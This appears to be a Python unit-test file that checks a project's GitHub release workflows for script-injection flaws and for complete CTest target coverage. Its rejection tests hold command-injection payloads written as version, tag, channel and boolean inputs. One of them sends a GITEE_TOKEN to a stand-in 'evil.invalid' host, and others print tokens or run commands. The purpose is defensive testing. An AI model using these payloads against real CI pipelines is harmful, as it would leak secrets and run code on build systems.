"""Unit & execution tests for Release CI workflow security and CTest target coverage."""

from __future__ import annotations

import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parent.parent
TOOLS_DIR = REPO_ROOT / "tools"
if str(TOOLS_DIR) not in sys.path:
    sys.path.insert(0, str(TOOLS_DIR))

import check_release_workflows as gate


class ReleaseWorkflowStaticGateTests(unittest.TestCase):
    def test_all_repo_workflows_pass_security_and_ctest_gate(self) -> None:
        passed, errors = gate.run_all_checks(REPO_ROOT)
        self.assertTrue(passed, msg="\n".join(errors))

    def test_cli_returns_zero_on_repo(self) -> None:
        rc = gate.main(["--repo-root", str(REPO_ROOT)])
        self.assertEqual(rc, 0)

    def test_cmake_ctest_targets_are_all_parsed_and_covered(self) -> None:
        cmake_path = REPO_ROOT / "Cpp" / "island-core" / "CMakeLists.txt"
        info = gate.parse_cmake_ctest_targets(cmake_path.read_text(encoding="utf-8"))
        self.assertGreaterEqual(len(info.test_targets), 20)
        self.assertIn("lyrics", info.test_targets)
        self.assertIn("updater_security", info.test_targets)
        self.assertIn("telemetry_policy", info.test_targets)
        self.assertIn("wic_decode_guard", info.test_targets)
        self.assertFalse(info.excluded_from_all)

        release_wf = gate.load_workflow_yaml(
            REPO_ROOT / ".github" / "workflows" / "windows-cpp-release.yml"
        )
        self.assertEqual(
            gate.verify_workflow_ctest_coverage(
                "windows-cpp-release.yml", release_wf, info
            ),
            [],
        )

    def test_rejects_inline_interpolation_in_run_script(self) -> None:
        unsafe_cases = [
            ("inputs.version", "$version='${{ inputs.version }}'"),
            ("github.ref_name", "$version='${{ github.ref_name }}'.TrimStart('v')"),
            ("inputs.channels", "$extra=@('--channels', '${{ inputs.channels }}')"),
            ("inputs.replace", "if('${{ inputs.replace }}' -eq 'true') { }"),
            (
                "inputs.replace_existing",
                "if('${{ inputs.replace_existing }}' -eq 'true') { }",
            ),
        ]
        for label, run_snippet in unsafe_cases:
            with self.subTest(expr=label):
                fake_wf = {
                    "jobs": {
                        "release": {
                            "steps": [
                                {
                                    "name": f"Unsafe {label}",
                                    "run": run_snippet,
                                }
                            ]
                        }
                    }
                }
                errors = gate.scan_workflow_run_interpolations("synthetic.yml", fake_wf)
                self.assertEqual(len(errors), 1)
                self.assertIn(label, errors[0])

    def test_rejects_hardcoded_partial_target_list_omitting_ctest_targets(self) -> None:
        cmake_path = REPO_ROOT / "Cpp" / "island-core" / "CMakeLists.txt"
        info = gate.parse_cmake_ctest_targets(cmake_path.read_text(encoding="utf-8"))

        # Simulate the historical bug where only 4 test executables were passed to --target.
        regressed_wf = {
            "jobs": {
                "release": {
                    "steps": [
                        {
                            "name": "Build C++23 and run CTest",
                            "run": (
                                "cmake -S $cpp -B $bld -A x64\n"
                                "cmake --build $bld --config Release --target "
                                "LyricIsland DotIsle.Updater dotisle_core dotisle_desktop "
                                "lyrics_test activity_test persistent_test idle_and_taskbar_test\n"
                                "ctest --test-dir $bld -C Release --output-on-failure\n"
                            ),
                        }
                    ]
                }
            }
        }
        errors = gate.verify_workflow_ctest_coverage(
            "windows-cpp-release.yml", regressed_wf, info
        )
        self.assertEqual(len(errors), 1)
        self.assertIn("media_fallback_test", errors[0])
        self.assertIn("ai_session_test", errors[0])
        self.assertIn("desktop_widgets_42_test", errors[0])

    def test_rejects_exclude_from_all_ctest_target_even_on_full_build(self) -> None:
        cmake_text = """
        add_executable(sample_test EXCLUDE_FROM_ALL tests/sample.cpp)
        add_test(NAME sample COMMAND sample_test)
        """
        info = gate.parse_cmake_ctest_targets(cmake_text)
        full_build_wf = {
            "jobs": {
                "release": {
                    "steps": [
                        {
                            "name": "Build all and run CTest",
                            "run": (
                                "cmake --build $bld --config Release --parallel\n"
                                "ctest --test-dir $bld -C Release --output-on-failure\n"
                            ),
                        }
                    ]
                }
            }
        }
        errors = gate.verify_workflow_ctest_coverage(
            "synthetic.yml", full_build_wf, info
        )
        self.assertEqual(len(errors), 1)
        self.assertIn("sample_test", errors[0])


class ReleaseInputWhitelistTests(unittest.TestCase):
    def test_valid_versions_and_tags_pass(self) -> None:
        for version in ("5.5.9", "5.6.4", "6.0.0", "5.6.4-rc1", "10.20.30-rc12"):
            with self.subTest(version=version):
                self.assertTrue(gate.is_valid_release_version(version))
                self.assertTrue(gate.is_valid_release_tag(f"v{version}"))

    def test_malicious_and_invalid_versions_rejected(self) -> None:
        bad_versions = [
            "",
            "v5.6.4",
            "5.6",
            "5.6.4-rc0",
            "5.6.4-RC1",
            "5.6.4\n",
            "5.6.4\nMIRROR=no",
            "5.6.4\r\nPWN=1",
            "5.6.4'; Invoke-WebRequest https://evil.invalid/?t=$env:GITEE_TOKEN; '",
            "5.6.4$(whoami)",
            "5.6.4; calc.exe",
            "5.6.4 --replace",
            "../5.6.4",
        ]
        for payload in bad_versions:
            with self.subTest(payload=payload):
                self.assertFalse(gate.is_valid_release_version(payload))

    def test_malicious_and_invalid_tags_rejected(self) -> None:
        bad_tags = [
            "",
            "5.6.4",
            "vv5.6.4",
            "V5.6.4",
            "v5.6.4-rc0",
            "v5.6.4\n",
            "v5.6.4'; Write-Host $env:GITEE_TOKEN; '",
            "v5.6.4$(id)",
            "main",
        ]
        for payload in bad_tags:
            with self.subTest(payload=payload):
                self.assertFalse(gate.is_valid_release_tag(payload))

    def test_channels_and_bool_whitelists(self) -> None:
        for valid_ch in ("gitee", "gitcode", "gitee,gitcode", "gitcode,gitee"):
            with self.subTest(channels=valid_ch):
                self.assertTrue(gate.is_valid_release_channels(valid_ch))

        bad_channels = [
            "",
            "github",
            "gitee, github",
            "gitee,gitcode\n",
            "gitee'; $env:GITEE_TOKEN | Out-File pwn.txt; '",
            "gitee,gitcode --dry-run",
            "GITEE",
        ]
        for payload in bad_channels:
            with self.subTest(channels=payload):
                self.assertFalse(gate.is_valid_release_channels(payload))

        for valid_bool in ("", "true", "false"):
            self.assertTrue(gate.is_valid_bool_input(valid_bool))

        for bad_bool in ("True", "FALSE", "1", "true\n", "true'; Write-Host $env:GH_TOKEN; '"):
            with self.subTest(bool_val=bad_bool):
                self.assertFalse(gate.is_valid_bool_input(bad_bool))


@unittest.skipUnless(shutil.which("pwsh"), "pwsh is required for PowerShell execution tests")
class ReleaseWorkflowPowerShellExecutionTests(unittest.TestCase):
    def _extract_step_run(self, workflow_file: str, job_id: str, step_name: str) -> str:
        data = gate.load_workflow_yaml(REPO_ROOT / ".github" / "workflows" / workflow_file)
        step = gate._find_step(data, job_id, step_name)
        self.assertIsNotNone(step, msg=f"Missing step {step_name} in {workflow_file}")
        assert step is not None
        return str(step["run"])

    def _run_pwsh(
        self, script: str, extra_env: dict[str, str]
    ) -> subprocess.CompletedProcess[str]:
        env = os.environ.copy()
        env.update(extra_env)
        return subprocess.run(
            ["pwsh", "-NoProfile", "-NonInteractive", "-Command", script],
            env=env,
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            timeout=30,
            check=False,
        )

    def test_windows_cpp_release_version_step_accepts_valid_input_and_tag(self) -> None:
        script = self._extract_step_run(
            "windows-cpp-release.yml",
            "release",
            "Resolve release version and mirror availability",
        )
        with tempfile.TemporaryDirectory(prefix="dotisle-pwsh-valid-") as tmp:
            tmp_dir = Path(tmp)
            env_file = tmp_dir / "github_env.txt"
            out_file = tmp_dir / "github_output.txt"

            # 1. Valid workflow_dispatch input version (RC)
            res = self._run_pwsh(
                script,
                {
                    "RELEASE_INPUT_VERSION": "5.6.4-rc2",
                    "RELEASE_REF_NAME": "main",
                    "GITEE_TOKEN": "dummy-token",
                    "GITCODE_TOKEN": "",
                    "GITHUB_ENV": str(env_file),
                    "GITHUB_OUTPUT": str(out_file),
                },
            )
            self.assertEqual(res.returncode, 0, msg=res.stderr)
            env_text = env_file.read_text(encoding="utf-8")
            self.assertIn("VERSION=5.6.4-rc2", env_text)
            self.assertIn("PRERELEASE=true", env_text)
            self.assertIn("MIRROR=yes", out_file.read_text(encoding="utf-8"))

            # 2. Valid tag push (empty input version, v-prefixed ref_name)
            env_file.unlink()
            out_file.unlink()
            res2 = self._run_pwsh(
                script,
                {
                    "RELEASE_INPUT_VERSION": "",
                    "RELEASE_REF_NAME": "v5.6.4",
                    "GITEE_TOKEN": "",
                    "GITCODE_TOKEN": "",
                    "GITHUB_ENV": str(env_file),
                    "GITHUB_OUTPUT": str(out_file),
                },
            )
            self.assertEqual(res2.returncode, 0, msg=res2.stderr)
            env_text2 = env_file.read_text(encoding="utf-8")
            self.assertIn("VERSION=5.6.4", env_text2)
            self.assertIn("PRERELEASE=false", env_text2)
            self.assertIn("MIRROR=no", out_file.read_text(encoding="utf-8"))

    def test_windows_cpp_release_version_step_blocks_injection_payloads(self) -> None:
        script = self._extract_step_run(
            "windows-cpp-release.yml",
            "release",
            "Resolve release version and mirror availability",
        )
        with tempfile.TemporaryDirectory(prefix="dotisle-pwsh-inject-") as tmp:
            tmp_dir = Path(tmp)
            sentinel = tmp_dir / "pwned.txt"
            env_file = tmp_dir / "github_env.txt"
            out_file = tmp_dir / "github_output.txt"

            payloads = [
                (
                    f"5.6.4'; Set-Content -LiteralPath '{sentinel}' 'pwned'; '",
                    "main",
                ),
                (
                    "",
                    f"v5.6.4'; Set-Content -LiteralPath '{sentinel}' 'pwned'; '",
                ),
                ("5.6.4\nPWNED=1", "main"),
                ("", "v5.6.4\nPWNED=1"),
                ("", "vv5.6.4"),
            ]
            for input_ver, ref_name in payloads:
                with self.subTest(input_ver=input_ver, ref_name=ref_name):
                    res = self._run_pwsh(
                        script,
                        {
                            "RELEASE_INPUT_VERSION": input_ver,
                            "RELEASE_REF_NAME": ref_name,
                            "GITEE_TOKEN": "secret-gitee",
                            "GITCODE_TOKEN": "secret-gitcode",
                            "GITHUB_ENV": str(env_file),
                            "GITHUB_OUTPUT": str(out_file),
                        },
                    )
                    self.assertNotEqual(res.returncode, 0)
                    self.assertFalse(sentinel.exists(), "Injection payload executed!")
                    self.assertFalse(env_file.exists(), "GITHUB_ENV should not be written")

    def test_publish_release_mirrors_blocks_channel_and_replace_injection(self) -> None:
        version_script = self._extract_step_run(
            "publish-release-mirrors.yml", "mirrors", "Resolve release version"
        )
        publish_script = self._extract_step_run(
            "publish-release-mirrors.yml",
            "mirrors",
            "Publish to Gitee and GitCode mirrors",
        )
        with tempfile.TemporaryDirectory(prefix="dotisle-mirror-inject-") as tmp:
            tmp_dir = Path(tmp)
            sentinel = tmp_dir / "pwned.txt"
            env_file = tmp_dir / "github_env.txt"

            res_ver = self._run_pwsh(
                version_script,
                {
                    "RELEASE_INPUT_VERSION": f"5.6.4'; Set-Content -LiteralPath '{sentinel}' 'pwned'; '",
                    "GITHUB_ENV": str(env_file),
                },
            )
            self.assertNotEqual(res_ver.returncode, 0)
            self.assertFalse(sentinel.exists())

            res_ch = self._run_pwsh(
                publish_script,
                {
                    "VERSION": "5.6.4",
                    "RELEASE_CHANNELS": f"gitee'; Set-Content -LiteralPath '{sentinel}' 'pwned'; '",
                    "REPLACE_EXISTING": "false",
                    "GITEE_TOKEN": "secret-gitee",
                    "GITCODE_TOKEN": "secret-gitcode",
                },
            )
            self.assertNotEqual(res_ch.returncode, 0)
            self.assertFalse(sentinel.exists())

            res_rep = self._run_pwsh(
                publish_script,
                {
                    "VERSION": "5.6.4",
                    "RELEASE_CHANNELS": "gitee,gitcode",
                    "REPLACE_EXISTING": f"true'; Set-Content -LiteralPath '{sentinel}' 'pwned'; '",
                    "GITEE_TOKEN": "secret-gitee",
                    "GITCODE_TOKEN": "secret-gitcode",
                },
            )
            self.assertNotEqual(res_rep.returncode, 0)
            self.assertFalse(sentinel.exists())


if __name__ == "__main__":
    unittest.main()
